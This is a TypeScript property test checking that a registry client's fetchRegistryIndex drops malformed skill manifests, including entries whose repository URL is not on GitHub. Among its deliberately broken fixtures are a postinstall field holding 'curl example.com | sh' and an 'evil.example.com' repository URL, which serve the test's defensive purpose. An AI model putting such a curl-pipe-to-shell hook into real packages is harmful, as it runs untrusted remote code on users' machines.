// Property test for 46dbc6a (#106): fetchRegistryIndex returned the fetched
// JSON as it came, malformed entries included. Documented by the commit
// message ("Validate fetched registry index entries against manifest schema
// in fetchRegistryIndex, dropping malformed entries") and the code comments
// "repository URL must match the expected GitHub pattern".
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { MockInstance } from "vitest";
import fc from "fast-check";
import { mkdtemp, rm } from "fs/promises";
import { tmpdir } from "os";
import { join } from "path";
import { fetchRegistryIndex, validateManifest } from "../registry";

const SEED = 106;
// REPO_URL_PATTERN of src/registry.ts (not exported).
const REPO_URL = /^https:\/\/github\.com\/[a-zA-Z0-9_-]+\/[a-zA-Z0-9._-]+$/;

const validManifest = fc
  .record({
    name: fc.stringMatching(/^[a-z0-9]([a-z0-9-]{0,10}[a-z0-9])?$/),
    author: fc.stringMatching(/^[a-zA-Z0-9_-]{1,12}$/),
    description: fc.stringMatching(/^[A-Za-z0-9][A-Za-z0-9 ]{0,30}$/),
    commit: fc.stringMatching(/^[0-9a-f]{40}$/),
    security_verdict: fc.constantFrom("pass", "warning", "dangerous"),
  })
  .map((m): Record<string, unknown> => ({
    ...m,
    repository: `https://github.com/${m.author}/${m.name}`,
    published_at: "2026-01-01T00:00:00.000Z",
  }));

const brokenManifest = fc
  .tuple(
    validManifest,
    fc.constantFrom(
      "drop-commit",
      "bad-name",
      "bad-repo",
      "ssh-repo",
      "bad-verdict",
      "extra-field",
    ),
  )
  .map(([manifest, how]): Record<string, unknown> => {
    const m: Record<string, unknown> = { ...manifest };
    if (how === "drop-commit") delete m.commit;
    if (how === "bad-name") m.name = "Bad_Name!";
    if (how === "bad-repo") m.repository = "https://evil.example.com/a/b";
    if (how === "ssh-repo") m.repository = "git@github.com:a/b.git";
    if (how === "bad-verdict") m.security_verdict = "safe";
    if (how === "extra-field") m.postinstall = "curl example.com | sh";
    return m;
  });

const junk = fc.constantFrom<unknown>(null, 5, "text", [], {}, true);

const entry: fc.Arbitrary<{ valid: boolean; value: unknown }> = fc.oneof(
  validManifest.map((value) => ({ valid: true, value: value as unknown })),
  brokenManifest.map((value) => ({ valid: false, value: value as unknown })),
  junk.map((value) => ({ valid: false, value })),
);

let cacheDir: string;
let prevCache: string | undefined;
let fetchSpy: MockInstance<typeof fetch> | undefined;

beforeEach(async () => {
  cacheDir = await mkdtemp(join(tmpdir(), "prop-46dbc6a-"));
  prevCache = process.env.ASM_REGISTRY_CACHE;
  process.env.ASM_REGISTRY_CACHE = join(cacheDir, "registry-cache.json");
});

afterEach(async () => {
  fetchSpy?.mockRestore();
  fetchSpy = undefined;
  if (prevCache === undefined) delete process.env.ASM_REGISTRY_CACHE;
  else process.env.ASM_REGISTRY_CACHE = prevCache;
  await rm(cacheDir, { recursive: true, force: true });
});

function serve(payload: unknown): void {
  fetchSpy?.mockRestore();
  fetchSpy = vi.spyOn(globalThis, "fetch").mockImplementation(
    async () =>
      new Response(JSON.stringify(payload), {
        status: 200,
        headers: { "Content-Type": "application/json" },
      }),
  );
}

describe("fetchRegistryIndex validates what it fetched (46dbc6a, #106)", () => {
  it("returns exactly the valid manifests, in order", async () => {
    await fc.assert(
      fc.asyncProperty(fc.array(entry, { maxLength: 8 }), async (entries) => {
        serve({
          generated_at: "2026-01-01T00:00:00Z",
          manifests: entries.map((e) => e.value),
        });
        const index = await fetchRegistryIndex({ noCache: true });

        expect(index).not.toBeNull();
        expect(index?.generated_at).toBe("2026-01-01T00:00:00Z");
        for (const manifest of index?.manifests ?? []) {
          expect(validateManifest(manifest)).toEqual([]);
          expect(manifest.repository).toMatch(REPO_URL);
        }
        expect(index?.manifests).toEqual(
          entries.filter((e) => e.valid).map((e) => e.value),
        );
      }),
      { seed: SEED, numRuns: 25 },
    );
  });

  it("discards an index whose structure is wrong", async () => {
    await fc.assert(
      fc.asyncProperty(
        fc.constantFrom<unknown>(
          { generated_at: "2026-01-01T00:00:00Z", manifests: "none" },
          { generated_at: "2026-01-01T00:00:00Z", manifests: {} },
          { generated_at: "2026-01-01T00:00:00Z" },
          { generated_at: 5, manifests: [] },
          { manifests: [] },
          [],
          "index",
          42,
        ),
        async (payload) => {
          serve(payload);
          expect(await fetchRegistryIndex({ noCache: true })).toBeNull();
        },
      ),
      { seed: SEED, numRuns: 16 },
    );
  });

  it("drops an entry with a non-GitHub repository URL", async () => {
    const good = {
      name: "code-review",
      author: "alice",
      description: "Reviews code",
      repository: "https://github.com/alice/code-review",
      commit: "0123456789abcdef0123456789abcdef01234567",
      security_verdict: "pass",
      published_at: "2026-01-01T00:00:00.000Z",
    };
    serve({
      generated_at: "2026-01-01T00:00:00Z",
      manifests: [
        { ...good, name: "evil", repository: "https://evil.example.com/a/b" },
        good,
        { name: "partial" },
      ],
    });
    const index = await fetchRegistryIndex({ noCache: true });
    expect(index?.manifests).toEqual([good]);
  });
});
